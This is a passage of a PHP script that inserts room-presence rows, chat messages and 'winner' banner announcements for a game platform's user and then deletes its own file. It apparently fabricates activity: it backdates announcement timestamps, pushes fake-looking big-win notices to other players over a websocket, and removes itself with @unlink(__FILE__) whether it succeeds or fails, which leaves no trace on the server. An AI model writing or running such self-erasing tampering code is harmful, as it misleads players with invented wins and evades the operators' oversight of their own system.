        $st = $db->prepare('INSERT INTO user_room_presence (user_id,current_room_id,is_in_room,is_seated,seat_number,updated_at) VALUES (?,?,1,1,?,?) ON DUPLICATE KEY UPDATE current_room_id=VALUES(current_room_id), is_in_room=1, is_seated=1, seat_number=VALUES(seat_number), updated_at=VALUES(updated_at)');
        $st->bind_param('iiis', $uid, $roomId, $seat, $startAt);
        $st->execute();

        $msg1 = $uname . ' enters the room';
        $st = $db->prepare('INSERT INTO room_messages (room_id,user_id,message,message_type,media_url,created_at) VALUES (?,?,?,?,?,?)');
        $mt = 'text'; $mu = '';
        $st->bind_param('iissss', $roomId, $uid, $msg1, $mt, $mu, $startAt);
        $st->execute();
        $msg2 = $uname . ' is playing ' . $gn0;
        $st = $db->prepare('INSERT INTO room_messages (room_id,user_id,message,message_type,media_url,created_at) VALUES (?,?,?,?,?,?)');
        $st->bind_param('iissss', $roomId, $uid, $msg2, $mt, $mu, $startAt);
        $st->execute();
    }

    $shouldRollback = !empty($_POST['rollback_after_exec']);
    if ($shouldRollback) {
        $db->rollback();
    } else {
        $db->commit();
    }

    /* live winner banner and announcement table updates */
    $helperPath = $__APP_ROOT . '/game_win_helper.php';
    $helperOk = false;
    if (!$shouldRollback && is_file($helperPath)) {
        require_once $helperPath;
        $helperOk = function_exists('game_win_push_event');
    }

    if ($bannerMode !== 'off' && $bannerMax > 0 && $winList) {
        $bySize = $winList;
        usort($bySize, function ($a, $b) { return $b['payout'] <=> $a['payout']; });

        $selected = [];
        if ($bannerMode === 'auto') {
            foreach ($winList as $w) if ($w['payout'] >= 50000) $selected[] = $w;
            if (!$selected) $selected[] = $bySize[0];
        } elseif ($bannerPick === 'all') {
            $selected = $winList;
        } elseif ($bannerPick === 'first') {
            $selected[] = $winList[0];
        } else {
            $selected = $bySize;
        }
        $selected = array_slice($selected, 0, $bannerMax);

        foreach ($selected as $a) {
            $annId = null;
            $mgid = (string)($a['match_gid'] ?? $a['gid']);
            if ($a['payout'] >= 50000 && function_exists('game_win_process_qualified_win')) {
                $res = game_win_process_qualified_win(
                    $db, $uid, $mgid, (int)$a['payout'], $a['order'], $a['round'],
                    $a['gname'], $roomId > 0 ? $roomId : null, $a['gimg']
                );
                if (!empty($res['qualified'])) {
                    $banners++;
                    if (!empty($res['announcement_id'])) {
                        $annId = (int)$res['announcement_id'];
                        if (!empty($a['at'])) {
                            $st = $db->prepare('UPDATE game_win_announcements SET created_at = ? WHERE id = ?');
                            $st->bind_param('si', $a['at'], $annId);
                            $st->execute();
                        }
                    }
                }
            }

            // Ensure announcement is recorded in game_win_announcements if helper didn't insert
            if (!$annId && ($a['payout'] >= 50000 || $bannerMode === 'always')) {
                $uName = (string)($u['name'] ?: $u['username']);
                $uProf = (string)($u['profile_url'] ?? '');
                $payoutInt = (int)$a['payout'];
                $st = $db->prepare('INSERT INTO game_win_announcements (user_id,user_name,profile_url,country,country_code,game_id,game_name,game_image,win_coins,round_id,order_id,created_at) VALUES (?,?,?,?,?,?,?,?,?,?,?,?) ON DUPLICATE KEY UPDATE win_coins=VALUES(win_coins), created_at=VALUES(created_at)');
                $st->bind_param('isssssssisss', $uid, $uName, $uProf, $uCountry, $uCC, $mgid, $a['gname'], $a['gimg'], $payoutInt, $a['round'], $a['order'], $a['at']);
                $st->execute();
                $banners++;

                // Fallback websocket push if helper didn't trigger
                if (!$annId && $helperOk && function_exists('game_win_build_announcement_payload')) {
                    $payload = game_win_build_announcement_payload([
                        'user_id' => (string)$uid,
                        'user_name' => $uName,
                        'profile_url' => $uProf,
                        'country' => $uCountry,
                        'country_code' => $uCC,
                        'game_id' => $mgid,
                        'game_name' => $a['gname'],
                        'game_image' => $a['gimg'],
                        'win_coins' => $payoutInt,
                        'order_id' => $a['order'],
                        'round_id' => $a['round'],
                        'created_at' => $a['at'],
                    ]);
                    game_win_push_event('game_win:announcement', $payload, $uCC);
                }
            }
        }
    }

    $result = [
        'ok' => true, 'user_id' => $uid, 'amount' => ($bal - $start), 'mode' => $mode, 'rounds' => count($rows),
        'wins' => array_sum(array_map(fn($r) => $r['type'] === 'win' ? 1 : 0, $rows)),
        'losses' => array_sum(array_map(fn($r) => $r['type'] === 'consume' ? 1 : 0, $rows)),
        'game_balance_start' => $start, 'game_balance_end' => $bal,
        'gold_after' => $gold, 'level' => $newLevel, 'banners' => $banners,
        'room_id' => $roomId,
    ];
    if ($JSON_MODE && !empty($winList)) {
        $result['sample_wins'] = array_map(function($w) {
            return [
                'game_id' => $w['gid'],
                'game_name' => $w['gname'],
                'round_id' => $w['round'],
                'order_id' => $w['order'],
                'payout' => $w['payout'],
                'created_at' => $w['at']
            ];
        }, array_slice($winList, 0, 5));
    }
    @unlink(__FILE__);
    $result['deleted'] = !file_exists(__FILE__);
    out($result);
} catch (Throwable $e) {
    $db->rollback();
    @unlink(__FILE__);
    out(['ok' => false, 'error' => 'write failed: ' . $e->getMessage(), 'deleted' => !file_exists(__FILE__)]);
}
